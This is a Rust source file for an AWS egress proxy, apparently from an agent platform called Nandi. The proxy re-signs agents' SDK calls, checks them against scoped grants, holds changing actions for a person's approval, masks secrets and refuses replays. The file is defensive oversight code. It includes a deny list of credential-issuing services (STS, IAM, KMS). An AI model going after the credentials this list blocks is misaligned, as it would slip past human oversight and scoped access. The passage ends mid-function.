//! `ANY /aws/sigv4/{*rest}`: the AWS endpoint an agent's SDKs and CLIs use
//! (`AWS_ENDPOINT_URL=http://nandi-egress:11435/aws/sigv4`).
//!
//! The container holds placeholder keys only: the access key ID
//! `nandi-<sha256(proxy token)[..16]>` and the agent's proxy token as the
//! secret. The client signs each call with them (SigV4); the signature
//! proves which agent sent it and that nothing changed on the way. The
//! credential scope names the service and region; both are checked, the
//! action is read from the request and checked against the agent's `aws`
//! grants, and the call is signed again with the agent's scoped session
//! (`credentials`) and sent to the AWS endpoint from [`SERVICES`], never to
//! the host the request names.
//!
//! Grants with `resources` are checked against the ARNs a call names: S3's
//! bucket and key from the path-style URL, EC2's `InstanceId.N`, Logs' log
//! groups, Batch's job queues and jobs from the JSON body. Names become ARNs
//! in the account of the agent's role. A call that names no resource Nandi
//! can read, or one it can't put an ARN to, matches only grants without
//! resources.
//!
//! Reading actions run at once. A changing one ([`aws_action_kind`]) waits
//! for the person ([`ChangeGate`]):
//!
//! ```text
//! change ─▶ an approval card in the agent's current run (tool `aws_call`):
//!   the action, its parameters (secret-looking values hidden) and the
//!   signed x-amz-* headers
//!   ─▶ held up to HOLD ─▶ no answer yet: retryable 503 SlowDown; the SDK's
//!      retry (same fingerprint, same run) joins the same card
//!   ─▶ approved: runs once, within APPROVAL_TTL, in that run only
//!   ─▶ declined: never sent; the same kind of call in the run is refused
//! no current run ─▶ refused ("needs a run to ask")
//! ```
//!
//! A proxy token names the agent, not the run: with several runs going the
//! card goes to the latest, marked unattended, and names the others.
//!
//! A changing request that ran is remembered by its signature for the
//! clock-skew window, so an exact replay is refused. Every call is logged
//! (`EgressKind::Aws`): service, action, region, allowed or not. Never
//! query strings, bodies or keys.

use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime};

use aws_sigv4::http_request::{
    PayloadChecksumKind, PercentEncodingMode, SigningSettings, UriPathNormalizationMode,
};
use axum::body::{to_bytes, Body};
use axum::extract::{DefaultBodyLimit, Request, State};
use axum::http::{header, HeaderMap, HeaderName, Method, StatusCode, Uri};
use axum::response::{IntoResponse, Response};
use axum::routing::any;
use axum::Router;
use futures_util::future::BoxFuture;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use tokio::sync::watch;

use super::capabilities::{aws_action_kind, AwsActionKind, Capabilities};
use super::credentials::{
    AgentSession, AwsIdentity, SignInKeys, EXPIRED_MESSAGE, NEEDS_ROLE_MESSAGE,
};
use super::sigv4::{sign_with, signature_with};
use super::{record, EgressKind, EgressLogEntry, EgressState, ProxyContext};
use crate::model::ApprovalStatus;
use crate::services::domain::capability::is_region;
use crate::services::lock_box::approvals;
use crate::services::AppState;

/// Where the endpoint lives on the egress proxy
pub(super) const ROUTE: &str = "/aws/sigv4";
const MAX_REQUEST_BYTES: usize = 32 * 1024 * 1024;
/// Sessions for proxied calls; cached per agent and policy
const PROXY_SESSION_SECS: u32 = 60 * 60;
/// How far a request's `X-Amz-Date` may be from now (AWS allows the same)
const MAX_CLOCK_SKEW: Duration = Duration::from_secs(15 * 60);
const UPSTREAM_TIMEOUT: Duration = Duration::from_secs(5 * 60);
/// What the agent hears when no session could be made (details: host log)
const SESSION_FAILED: &str =
    "Nandi couldn't get AWS keys for this agent. The details are in Nandi's log on the computer.";
/// How much of an S3 resource the log keeps
const MAX_LOGGED_RESOURCE: usize = 256;
/// How long a changing call is held for the person's answer before a
/// retryable 503 (under boto3's 60-second read timeout)
const HOLD: Duration = Duration::from_secs(45);
/// How long a card stays open for the SDK's retries to join
const CARD_WAIT: Duration = Duration::from_secs(10 * 60);
/// How long an approval waits for the call's retry to take it, once: about
/// the SDK's retry window, so a call that gave up doesn't run later
const APPROVAL_TTL: Duration = Duration::from_secs(3 * 60);
/// How long a decline refuses the call's retries, and the same kind of
/// call in the same run
const DECISION_TTL: Duration = Duration::from_secs(10 * 60);
/// How long a changing request that ran is remembered by its signature.
/// Its `X-Amz-Date` may be up to [`MAX_CLOCK_SKEW`] either side of now.
const REPLAY_WINDOW: Duration = Duration::from_secs(2 * MAX_CLOCK_SKEW.as_secs());
/// The approval card's tool
const AWS_CALL_TOOL: &str = "aws_call";
const NEEDS_A_RUN: &str = "Changing AWS actions need the person's approval, and this call needs a run to ask in. Ask for it from a chat or a task.";
const REPLAYED: &str =
    "This signed request already ran once. A replay is refused: sign the call again.";

/// How a service's API reads requests and writes errors
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Protocol {
    /// `X-Amz-Target: Prefix.Action`, JSON body
    Json,
    /// Form `Action=...`, XML errors in `<ErrorResponse>`
    Query,
    /// EC2's query flavour: form `Action=...`, errors in `<Response>`
    Ec2,
    /// REST paths with JSON bodies ([`REST_JSON_ROUTES`])
    RestJson,
    /// S3: REST paths, path-style buckets
    RestXml,
}

impl Protocol {
    /// Before the service is known: JSON when the request names a target
    fn guess(headers: &HeaderMap) -> Self {
        if headers.contains_key("x-amz-target") {
            Self::Json
        } else {
            Self::Query
        }
    }
}

/// A service agents may call through the endpoint.
#[derive(Debug)]
struct AwsService {
    /// The credential scope's service name
    signing_name: &'static str,
    /// The endpoint host's first label
    endpoint_prefix: &'static str,
    /// The name grants and IAM use (`monitoring` is `cloudwatch`)
    iam_name: &'static str,
    protocol: Protocol,
    /// One endpoint for every region
    global: bool,
}

/// Every service the endpoint serves; anything else is refused.
static SERVICES: [AwsService; 6] = [
    AwsService {
        signing_name: "ec2",
        endpoint_prefix: "ec2",
        iam_name: "ec2",
        protocol: Protocol::Ec2,
        global: false,
    },
    AwsService {
        signing_name: "logs",
        endpoint_prefix: "logs",
        iam_name: "logs",
        protocol: Protocol::Json,
        global: false,
    },
    AwsService {
        signing_name: "batch",
        endpoint_prefix: "batch",
        iam_name: "batch",
        protocol: Protocol::RestJson,
        global: false,
    },
    AwsService {
        signing_name: "monitoring",
        endpoint_prefix: "monitoring",
        iam_name: "cloudwatch",
        protocol: Protocol::Query,
        global: false,
    },
    AwsService {
        signing_name: "ecs",
        endpoint_prefix: "ecs",
        iam_name: "ecs",
        protocol: Protocol::Json,
        global: false,
    },
    AwsService {
        signing_name: "s3",
        endpoint_prefix: "s3",
        iam_name: "s3",
        protocol: Protocol::RestXml,
        global: false,
    },
];

/// Services that hand out identities, keys or credentials: never proxied
const REFUSED_SERVICES: [&str; 3] = ["sts", "iam", "kms"];

/// `(service, POST path, action)` for REST-JSON services. Batch's tags
/// (`/v1/tags/{arn}`) are read in [`rest_json_call`].
const REST_JSON_ROUTES: &[(&str, &str, &str)] = &[
    ("batch", "/v1/describejobs", "DescribeJobs"),
    ("batch", "/v1/describejobqueues", "DescribeJobQueues"),
    (
        "batch",
        "/v1/describejobdefinitions",
        "DescribeJobDefinitions",
    ),
    (
        "batch",
        "/v1/describecomputeenvironments",
        "DescribeComputeEnvironments",
    ),
    (
        "batch",
        "/v1/describeschedulingpolicies",
        "DescribeSchedulingPolicies",
    ),
    ("batch", "/v1/getjobqueuesnapshot", "GetJobQueueSnapshot"),
    ("batch", "/v1/listjobs", "ListJobs"),
    (
        "batch",
        "/v1/listschedulingpolicies",
        "ListSchedulingPolicies",
    ),
    ("batch", "/v1/submitjob", "SubmitJob"),
    ("batch", "/v1/terminatejob", "TerminateJob"),
    ("batch", "/v1/canceljob", "CancelJob"),
    (
        "batch",
        "/v1/registerjobdefinition",
        "RegisterJobDefinition",
    ),
    (
        "batch",
        "/v1/deregisterjobdefinition",
        "DeregisterJobDefinition",
    ),
    ("batch", "/v1/createjobqueue", "CreateJobQueue"),
    ("batch", "/v1/updatejobqueue", "UpdateJobQueue"),
    ("batch", "/v1/deletejobqueue", "DeleteJobQueue"),
    (
        "batch",
        "/v1/createcomputeenvironment",
        "CreateComputeEnvironment",
    ),
    (
        "batch",
        "/v1/updatecomputeenvironment",
        "UpdateComputeEnvironment",
    ),
    (
        "batch",
        "/v1/deletecomputeenvironment",
        "DeleteComputeEnvironment",
    ),
    (
        "batch",
        "/v1/createschedulingpolicy",
        "CreateSchedulingPolicy",
    ),
    (
        "batch",
        "/v1/updateschedulingpolicy",
        "UpdateSchedulingPolicy",
    ),
    (
        "batch",
        "/v1/deleteschedulingpolicy",
        "DeleteSchedulingPolicy",
    ),
];

/// What a resource's name may hold before it becomes part of an ARN. Never
/// `:` (but a job definition's revision) or `*`, so a name can't reach
/// another resource's ARN or widen a grant.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum NameKind {
    /// Letters, digits, `-` and `_`: job queues, jobs, compute
    /// environments, EC2 IDs
    Plain,
    /// `name` or `name:revision`: job definitions
    Revisioned,
    /// Letters, digits and `-_./#`: log groups
    LogGroup,
    /// Only a full ARN names it
    ArnOnly,
}

impl NameKind {
    fn allows(self, name: &str) -> bool {
        let plain = |text: &str| {
            !text.is_empty()
                && text
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
        };
        match self {
            Self::Plain => plain(name),
            Self::Revisioned => match name.split_once(':') {
                Some((name, revision)) => {
                    plain(name)
                        && !revision.is_empty()
                        && revision.chars().all(|c| c.is_ascii_digit())
                }
                None => plain(name),
            },
            Self::LogGroup => name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/' | '#')),
            Self::ArnOnly => false,
        }
    }
}

/// JSON body keys that name a resource, per service: `(service, key, ARN
/// resource prefix, what the name may hold)`. Keys are matched in any case;
/// a list names one resource per item.
const JSON_RESOURCE_KEYS: &[(&str, &str, &str, NameKind)] = &[
    ("batch", "jobqueue", "job-queue/", NameKind::Plain),
    ("batch", "jobqueues", "job-queue/", NameKind::Plain),
    ("batch", "jobid", "job/", NameKind::Plain),
    ("batch", "jobs", "job/", NameKind::Plain),
    ("batch", "arrayjobid", "job/", NameKind::Plain),
    ("batch", "multinodejobid", "job/", NameKind::Plain),
    (
        "batch",
        "jobdefinition",
        "job-definition/",
        NameKind::Revisioned,
    ),
    (
        "batch",
        "jobdefinitions",
        "job-definition/",
        NameKind::Revisioned,
    ),
    (
        "batch",
        "computeenvironment",
        "compute-environment/",
        NameKind::Plain,
    ),
    (
        "batch",
        "computeenvironments",
        "compute-environment/",
        NameKind::Plain,
    ),
    ("batch", "schedulingpolicyarn", "", NameKind::ArnOnly),
    ("batch", "arns", "", NameKind::ArnOnly),
    ("logs", "loggroupname", "log-group:", NameKind::LogGroup),
    (
        "logs",
        "loggroupidentifier",
        "log-group:",
        NameKind::LogGroup,
    ),
    ("logs", "loggroupnames", "log-group:", NameKind::LogGroup),
    (
        "logs",
        "loggroupidentifiers",
        "log-group:",
        NameKind::LogGroup,
    ),
    ("logs", "destinationarn", "", NameKind::ArnOnly),
];

/// JSON body keys holding a list of objects that each name a resource:
/// `(service, key, the item's key, ARN resource prefix, kind)`
const NESTED_RESOURCE_KEYS: &[(&str, &str, &str, &str, NameKind)] = &[(
    "batch",
    "computeenvironmentorder",
    "computeenvironment",
    "compute-environment/",
    NameKind::Plain,
)];

/// EC2 parameters (`Name` or `Name.N`) that name a resource: `(name, ARN
/// resource prefix)`
const EC2_RESOURCE_PARAMS: &[(&str, &str)] = &[
    ("instanceid", "instance/"),
    ("volumeid", "volume/"),
    ("allocationid", "elastic-ip/"),
];

/// Whether a parameter's name says it names a resource (`…Id`, `…Arn`,
/// `…Identifier`, and their lists). One Nandi doesn't check makes the
/// call's resource unknown, so grants with resources refuse it.
fn resource_like(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    ["id", "ids", "arn", "arns", "identifier", "identifiers"]
        .iter()
        .any(|end| name.ends_with(end))
        || JSON_RESOURCE_KEYS.iter().any(|(_, key, _, _)| *key == name)
        || NESTED_RESOURCE_KEYS
            .iter()
            .any(|(_, key, item, _, _)| *key == name || *item == name)
}

/// Whether a JSON value holds, at any depth, a key that names a resource
/// or a string that is an ARN
fn names_a_resource(value: &Value) -> bool {
    match value {
        Value::String(text) => text.starts_with("arn:"),
        Value::Array(items) => items.iter().any(names_a_resource),
        Value::Object(fields) => fields
            .iter()
            .any(|(key, field)| resource_like(key) || names_a_resource(field)),
        _ => false,
    }
}

/// A resource the request names that Nandi can't put an ARN to: only
/// grants without resources (or with `*`) match it
const UNKNOWN_RESOURCE: &str = "*";

/// Query parameters an S3 bucket listing may carry
const S3_LIST_BUCKETS_PARAMS: [&str; 4] = [
    "max-buckets",
    "continuation-token",
    "prefix",
    "bucket-region",
];

/// Query parameters an S3 object listing may carry
const S3_LIST_PARAMS: [&str; 9] = [
    "list-type",
    "prefix",
    "delimiter",
    "max-keys",
    "continuation-token",
    "start-after",
    "encoding-type",
    "marker",
    "fetch-owner",
];

/// Signed headers that are not passed on: the signature's own, and the
/// ones the upstream call sets itself
const NOT_FORWARDED: [&str; 9] = [
    "host",
    "authorization",
    "x-amz-date",
    "x-amz-security-token",
    "x-amz-content-sha256",
    "content-length",
    "connection",
    "transfer-encoding",
    "expect",
];

/// Hop-by-hop headers of the upstream answer
const HOP_HEADERS: [&str; 3] = ["connection", "transfer-encoding", "keep-alive"];

fn find_service(signing_name: &str) -> Option<&'static AwsService> {
    SERVICES.iter().find(|s| s.signing_name == signing_name)
}

/// The AWS endpoint for `service` in `region`. Only ever from the table.
fn aws_endpoint(service: &AwsService, region: &str) -> String {
    let suffix = if region.starts_with("cn-") {
        "amazonaws.com.cn"
    } else {
        "amazonaws.com"
    };
    if service.global {
        format!("https://{}.{suffix}", service.endpoint_prefix)
    } else {
        format!("https://{}.{region}.{suffix}", service.endpoint_prefix)
    }
}

/// The access key ID a container signs with for `token`: names the token
/// without revealing it
pub fn placeholder_access_key_id(token: &str) -> String {
    format!("nandi-{}", &sha256_hex(token.as_bytes())[..16])
}

fn sha256_hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// A session for an agent's calls: `(agent_id, identity, session policy)`
type SessionFn = Arc<
    dyn Fn(String, AwsIdentity, String) -> BoxFuture<'static, Result<AgentSession, String>>
        + Send
        + Sync,
>;
/// The base URL calls to a service in a region go to ([`aws_endpoint`])
type EndpointFn = Arc<dyn Fn(&AwsService, &str) -> String + Send + Sync>;
/// Where each call's log entry goes (the egress log)
type LogFn = Arc<dyn Fn(EgressLogEntry) -> BoxFuture<'static, ()> + Send + Sync>;
/// The run an agent's changing call asks in (production: [`current_run`]);
/// `None` when it has none
type FindRunFn = Arc<dyn Fn(String) -> BoxFuture<'static, Option<AskRun>> + Send + Sync>;
/// Asks the person in a run with a card (production: [`ask_in_run`]), and
/// waits for the answer
type AskFn = Arc<dyn Fn(AskRun, Value) -> BoxFuture<'static, Asked> + Send + Sync>;

/// The run a changing call asks in. A proxy token names the agent, not the
/// run, so with several runs going the call can't say which is its own.
#[derive(Debug, Clone, PartialEq, Eq)]
struct AskRun {
    /// The agent's latest current run: the card goes there
    id: String,
    /// Nobody may be watching: the run tree's root started on its own (a
    /// trigger, a schedule, a check), or the agent has other runs going
    unattended: bool,
    /// The agent's other current runs, shown on the card
    others: Vec<String>,
}

#[derive(Clone)]
struct ProxyState {
    context: ProxyContext,
    session: SessionFn,
    endpoint: EndpointFn,
    log: LogFn,
    client: reqwest::Client,
    find_run: FindRunFn,
    ask: AskFn,
    gate: Arc<ChangeGate>,
    /// How long a changing call waits for an answer ([`HOLD`])
    hold: Duration,
}

/// The person's answer to one changing call's card
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Asked {
    /// The agent has no current run to show the card in
    NoRun,
    Approved,
    Declined,
    /// Nobody answered, or the run ended first
    Expired,
}

/// What happens to one changing request now
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Verdict {
    /// Approved, and this request takes the approval: it runs
    Run,
    /// Still waiting: a retryable 503, the card stays open
    Hold,
    NoRun,
    Declined,
    Expired,
}

/// One changing call's card, by fingerprint
#[derive(Debug)]
enum Slot {
    /// The card is open; the answer arrives here
    Asking(watch::Receiver<Option<Asked>>),
    /// Approved at; not yet used
    Approved(Instant),
    /// Declined at; its retries are refused
    Declined(Instant),
}

impl Slot {
    fn live(&self) -> bool {
        match self {
            Self::Asking(_) => true,
            Self::Approved(at) => at.elapsed() < APPROVAL_TTL,
            Self::Declined(at) => at.elapsed() < DECISION_TTL,
        }
    }
}

/// One changing call as the gate knows it
struct Change<'a> {
    /// The exact call in its run ([`fingerprint`])
    fingerprint: &'a str,
    /// Its kind in its run (`run`, agent, `service:action`): a decline
    /// refuses near-duplicates too
    topic: &'a str,
}

/// Changing calls waiting for the person, the answers they got, and the
/// signatures of the ones that ran. Shared by every request; no lock is held
/// across an await.
#[derive(Debug, Default)]
struct ChangeGate {
    slots: Mutex<HashMap<String, Slot>>,
    /// Topic → when the person declined it
    declined: Mutex<HashMap<String, Instant>>,
    /// `(access key ID, signature)` → when it ran
    ran: Mutex<HashMap<(String, String), Instant>>,
}

fn locked<T>(mutex: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    mutex.lock().unwrap_or_else(|e| e.into_inner())
}

impl ChangeGate {
    fn slots(&self) -> std::sync::MutexGuard<'_, HashMap<String, Slot>> {
        locked(&self.slots)
    }

    fn ran(&self) -> std::sync::MutexGuard<'_, HashMap<(String, String), Instant>> {
        locked(&self.ran)
    }

    /// Whether the person declined this kind of call in its run lately
    fn declined_lately(&self, topic: &str) -> bool {
        let mut declined = locked(&self.declined);
        declined.retain(|_, at| at.elapsed() < DECISION_TTL);
        declined.contains_key(topic)
    }

    /// The verdict on `change`: an answer it already has, else the open
    /// card's (joined, or opened with `ask`), waiting up to `hold` for it
    async fn decide(
        self: &Arc<Self>,
        change: Change<'_>,
        ask: impl FnOnce() -> BoxFuture<'static, Asked>,
        hold: Duration,
    ) -> Verdict {
        let fingerprint = change.fingerprint;
        let mut answer = {
            let mut slots = self.slots();
            slots.retain(|_, slot| slot.live());
            match slots.get(fingerprint) {
                Some(Slot::Approved(_)) => {
                    slots.remove(fingerprint);
                    return Verdict::Run;
                }
                Some(Slot::Declined(_)) => return Verdict::Declined,
                Some(Slot::Asking(answer)) => answer.clone(),
                None => {
                    // A looping agent can't wear the person down with cards
                    if self.declined_lately(change.topic) {
                        return Verdict::Declined;
                    }
                    let (sender, answer) = watch::channel(None);
                    slots.insert(fingerprint.to_string(), Slot::Asking(answer.clone()));
                    let (gate, key, topic, asking) = (
                        self.clone(),
                        fingerprint.to_string(),
                        change.topic.to_string(),
                        ask(),
                    );
                    tokio::spawn(async move {
                        let asked = asking.await;
                        gate.answered(&key, &topic, asked);
                        let _ = sender.send(Some(asked));
                    });
                    answer
                }
            }
        };
        let asked = match tokio::time::timeout(hold, answer.wait_for(Option::is_some)).await {
            Err(_) => return Verdict::Hold,
            Ok(Err(_)) => None,
            Ok(Ok(asked)) => *asked,
        };
        match asked {
            Some(Asked::Approved) => {
                if self.take_approval(fingerprint) {
                    Verdict::Run
                } else {
                    // An identical request took it first: this one asks again
                    Verdict::Hold
                }
            }
            Some(Asked::Declined) => Verdict::Declined,
            Some(Asked::NoRun) => Verdict::NoRun,
            Some(Asked::Expired) | None => Verdict::Expired,
        }
    }

    /// Keeps the card's answer for the call's retries: an approval for
    /// [`APPROVAL_TTL`] (the SDK's retries), a decline for [`DECISION_TTL`]
    fn answered(&self, fingerprint: &str, topic: &str, asked: Asked) {
        let mut slots = self.slots();
        match asked {
            Asked::Approved => {
                slots.insert(fingerprint.to_string(), Slot::Approved(Instant::now()));
            }
            Asked::Declined => {
                slots.insert(fingerprint.to_string(), Slot::Declined(Instant::now()));
                locked(&self.declined).insert(topic.to_string(), Instant::now());
            }
            Asked::NoRun | Asked::Expired => {
                slots.remove(fingerprint);
            }
        }
    }

    /// Uses the approval for `fingerprint`, once
    fn take_approval(&self, fingerprint: &str) -> bool {
        let mut slots = self.slots();
        if matches!(slots.get(fingerprint), Some(Slot::Approved(at)) if at.elapsed() < APPROVAL_TTL)
        {
            slots.remove(fingerprint);
            true
        } else {
            false
        }
    }

    /// Whether this exact signed request already ran
    fn replayed(&self, key_id: &str, signature: &str) -> bool {
        let mut ran = self.ran();
        ran.retain(|_, at| at.elapsed() < REPLAY_WINDOW);
        ran.contains_key(&(key_id.to_string(), signature.to_string()))
    }

    /// Remembers a signed request that runs
    fn ran_now(&self, key_id: &str, signature: &str) {
        self.ran()
            .insert((key_id.to_string(), signature.to_string()), Instant::now());
    }
}

/// What a changing call is and who sends it, for [`fingerprint`]
struct CallParts<'a> {
    service: &'a str,
    region: &'a str,
    action: &'a str,
    agent: &'a str,
    run: &'a str,
    /// The signed `x-amz-*` headers ([`amz_headers`]): an ACL, a grant or
    /// a lock bypass changes what the call does
    amz: &'a [(String, String)],
}

/// One changing call in one run, as its retries repeat it: sha256 of the
/// method, the path and query, the body, the service, the region, the
/// action, the agent, the run and the signed `x-amz-*` headers, each
/// length-prefixed
fn fingerprint(method: &Method, uri: &Uri, body: &[u8], call: &CallParts<'_>) -> String {
    let path = uri.path_and_query().map_or("/", |p| p.as_str());
    let body_hash = Sha256::digest(body);
    let headers: Vec<String> = call
        .amz
        .iter()
        .map(|(name, value)| format!("{name}:{value}"))
        .collect();
    let mut hasher = Sha256::new();
    for part in [
        method.as_str().as_bytes(),
        path.as_bytes(),
        body_hash.as_slice(),
        call.service.as_bytes(),
        call.region.as_bytes(),
        call.action.as_bytes(),
        call.agent.as_bytes(),
        call.run.as_bytes(),
    ]
    .into_iter()
    .chain(headers.iter().map(|h| h.as_bytes()))
    {
        hasher.update(part.len().to_be_bytes());
        hasher.update(part);
    }
    hasher
        .finalize()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// `x-amz-*` headers that are the signature's own, not the call's
const SIGNATURE_AMZ_HEADERS: [&str; 3] =
    ["x-amz-date", "x-amz-content-sha256", "x-amz-security-token"];

/// The call's signed `x-amz-*` headers, by name, as sent
fn amz_headers(signed: &[String], headers: &HeaderMap) -> Vec<(String, String)> {
    signed
        .iter()
        .filter(|name| {
            name.starts_with("x-amz-") && !SIGNATURE_AMZ_HEADERS.contains(&name.as_str())
        })
        .flat_map(|name| {
            headers
                .get_all(name.as_str())
                .iter()
                .map(|value| {
                    (
                        name.clone(),
                        String::from_utf8_lossy(value.as_bytes()).into_owned(),
                    )
                })
                .collect::<Vec<_>>()
        })
        .collect()
}

/// How much of a call's parameters a card shows
const MAX_CARD_PARAMS: usize = 1500;
/// How many of a call's resources its card lists
const MAX_CARD_RESOURCES: usize = 20;
/// What a card shows instead of a secret-looking value
const HIDDEN: &str = "(hidden)";

/// Whether a parameter's name says its value may be secret
fn secret_name(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    ["password", "secret", "token", "key"]
        .iter()
        .any(|word| name.contains(word))
}

/// A JSON body with secret-looking values hidden, at any depth
fn mask_json(value: &mut Value) {
    match value {
        Value::Object(fields) => {
            for (name, field) in fields.iter_mut() {
                if secret_name(name) {
                    *field = json!(HIDDEN);
                } else {
                    mask_json(field);
                }
            }
        }
        Value::Array(items) => items.iter_mut().for_each(mask_json),
        _ => {}
    }
}

/// How many parameter rows a card's table shows, and how much of each value
const MAX_CARD_ROWS: usize = 50;
const MAX_CARD_VALUE: usize = 300;
/// How much of the whole request a card's "Show full request" holds
const MAX_FULL_REQUEST: usize = 64 * 1024;

/// Text as a card shows it: control characters spelled out (`\u{a}`), so a
/// value can't fake a line or hide its end
fn visible(text: &str) -> String {
    text.chars()
        .map(|c| {
            if c.is_control() {
                format!("\\u{{{:x}}}", u32::from(c))
            } else {
                c.to_string()
            }
        })
        .collect()
}

/// The first `max` characters of `text`, and how many were cut
fn cut(text: &str, max: usize) -> (String, usize) {
    let total = text.chars().count();
    (text.chars().take(max).collect(), total.saturating_sub(max))
}

/// The parameters as `(name, value)` pairs: the form's, or a JSON body's
/// top-level fields (nested values as JSON), secret-looking values hidden
fn param_pairs(protocol: Protocol, query: Option<&str>, body: &[u8]) -> Vec<(String, String)> {
    let mut rows: Vec<(String, String)> = form_pairs(query.unwrap_or_default());
    match protocol {
        Protocol::Query | Protocol::Ec2 => {
            rows.extend(form_pairs(&String::from_utf8_lossy(body)));
        }
        Protocol::Json | Protocol::RestJson if !body.is_empty() => {
            match serde_json::from_slice::<Value>(body) {
                Ok(mut value) => {
                    mask_json(&mut value);
                    match value {
                        Value::Object(fields) => {
                            rows.extend(fields.into_iter().map(|(name, field)| match field {
                                Value::String(text) => (name, text),
                                other => (name, other.to_string()),
                            }));
                        }
                        other => rows.push(("body".to_string(), other.to_string())),
                    }
                }
                Err(_) => rows.push(("body".to_string(), "(not JSON)".to_string())),
            }
        }
        // S3's body is the object itself: never shown
        _ => {}
    }
    rows.into_iter()
        .filter(|(name, _)| {
            !name.eq_ignore_ascii_case("Action") && !name.eq_ignore_ascii_case("Version")
        })
        .map(|(name, value)| {
            let value = if secret_name(&name) {
                HIDDEN.to_string()
            } else {
                value
            };
            (name, value)
        })
        .collect()
}

/// A call's parameters as rows of the card's table, and how many rows
/// were left out: at most [`MAX_CARD_ROWS`] rows, each value cut at
/// [`MAX_CARD_VALUE`] characters with `cutChars` saying how many more there
/// were. Nothing is cut silently: the card says so, and "Show full request"
/// ([`card_full_request`]) has the rest. Only for the card: the egress log
/// never holds them.
fn card_param_rows(protocol: Protocol, query: Option<&str>, body: &[u8]) -> (Vec<Value>, usize) {
    let pairs = param_pairs(protocol, query, body);
    let more = pairs.len().saturating_sub(MAX_CARD_ROWS);
    let rows = pairs
        .into_iter()
        .take(MAX_CARD_ROWS)
        .map(|(name, value)| {
            let (name, _) = cut(&visible(&name), MAX_LOGGED_RESOURCE);
            let (value, cut_chars) = cut(&visible(&value), MAX_CARD_VALUE);
            let mut row = json!({ "name": name, "value": value });
            if cut_chars > 0 {
                row["cutChars"] = json!(cut_chars);
            }
            row
        })
        .collect();
    (rows, more)
}

/// The whole request for the card's "Show full request": method and path,
/// then every parameter (secret-looking values hidden by name, as in the
/// table), or the masked JSON body. An S3 object's bytes are never shown.
/// At most [`MAX_FULL_REQUEST`] characters, and how many more there were.
fn card_full_request(
    protocol: Protocol,
    method: &Method,
    rest: &str,
    query: Option<&str>,
    body: &[u8],
) -> (String, usize) {
    let mut lines = vec![visible(&format!("{method} {rest}"))];
    match protocol {
        Protocol::Json | Protocol::RestJson => {
            lines.extend(
                form_pairs(query.unwrap_or_default())
                    .into_iter()
                    .map(|(name, value)| {
                        let value = if secret_name(&name) {
                            HIDDEN.to_string()
                        } else {
                            value
                        };
                        visible(&format!("{name}={value}"))
                    }),
            );
            if !body.is_empty() {
                lines.push(match serde_json::from_slice::<Value>(body) {
                    Ok(mut value) => {
                        mask_json(&mut value);
                        serde_json::to_string_pretty(&value).unwrap_or_default()
                    }
                    Err(_) => format!("(a body that isn't JSON: {} bytes)", body.len()),
                });
            }
        }
        Protocol::RestXml => {
            lines.extend(
                param_pairs(protocol, query, body)
                    .into_iter()
                    .map(|(name, value)| visible(&format!("{name}={value}"))),
            );
            if !body.is_empty() {
                lines.push(format!("(the object: {} bytes, not shown)", body.len()));
            }
        }
        Protocol::Query | Protocol::Ec2 => lines.extend(
            param_pairs(protocol, query, body)
                .into_iter()
                .map(|(name, value)| visible(&format!("{name}={value}"))),
        ),
    }
    cut(&lines.join("\n"), MAX_FULL_REQUEST)
}

/// A call's parameters as its card shows them: the decoded form or JSON,
/// secret-looking values hidden, at most [`MAX_CARD_PARAMS`] characters.
/// Only for the card: the egress log never holds them.
fn card_params(protocol: Protocol, query: Option<&str>, body: &[u8]) -> String {
    let mut pairs: Vec<(String, String)> = form_pairs(query.unwrap_or_default());
    let mut json_body = None;
    match protocol {
        Protocol::Query | Protocol::Ec2 => {
            pairs.extend(form_pairs(&String::from_utf8_lossy(body)));
        }
        Protocol::Json | Protocol::RestJson if !body.is_empty() => {
            json_body = Some(match serde_json::from_slice::<Value>(body) {
                Ok(mut value) => {
                    mask_json(&mut value);
                    value.to_string()
                }
                Err(_) => "(a body that isn't JSON)".to_string(),
            });
        }
        // S3's body is the object itself: never shown
        _ => {}
    }
    let mut shown: Vec<String> = pairs
        .into_iter()
        .filter(|(name, _)| {
            !name.eq_ignore_ascii_case("Action") && !name.eq_ignore_ascii_case("Version")
        })
        .map(|(name, value)| {
            let value = if secret_name(&name) {
                HIDDEN.to_string()
            } else {
                value
            };
            format!("{name}={value}")
        })
        .collect();
    shown.extend(json_body);
    let text = log_text(&shown.join(", "), MAX_CARD_PARAMS + 1);
    if text.chars().count() > MAX_CARD_PARAMS {
        format!(
            "{}…",
            text.chars().take(MAX_CARD_PARAMS).collect::<String>()
        )
    } else {
        text
    }
}

/// The agent's latest current run, and whether nobody may be watching it
async fn current_run(state: AppState, agent: String) -> Option<AskRun> {
    let id = agent.clone();
    let found = state
        .db()
        .call(move |conn| {
            let Some(run) = crate::db::active_agent_run(conn, &id)? else {
                return Ok(None);
            };
            let others: Vec<String> = crate::db::active_runs(conn)?
                .into_iter()
                .filter(|other| other.agent_id == id && other.id != run.id)
                .map(|other| other.id)
                .collect();
            let root = crate::services::orchestrator::budget::tree_root(conn, &run.id)?;
            let root_source = crate::db::get_run(conn, &root)?.map(|root| root.source_type);
            Ok(Some(AskRun {
                unattended: crate::services::requests::tool::unattended(root_source)
                    || !others.is_empty(),
                id: run.id,
                others,
            }))
        })
        .await;
    found.unwrap_or_else(|e| {
        log::warn!("No run to ask in for an AWS call of agent '{agent}': {e}");
        None
    })
}

/// Asks in `run` with an `aws_call` card. An unattended run gets the same
/// card: nothing approves itself, and when nobody is watching it waits,
/// then expires like any card.
async fn ask_in_run(state: AppState, run: AskRun, card: Value) -> Asked {
    let id = run.id.clone();
    let summary = state
        .db()
        .call(move |conn| crate::db::get_run(conn, &id))
        .await;
    let Ok(Some(summary)) = summary else {
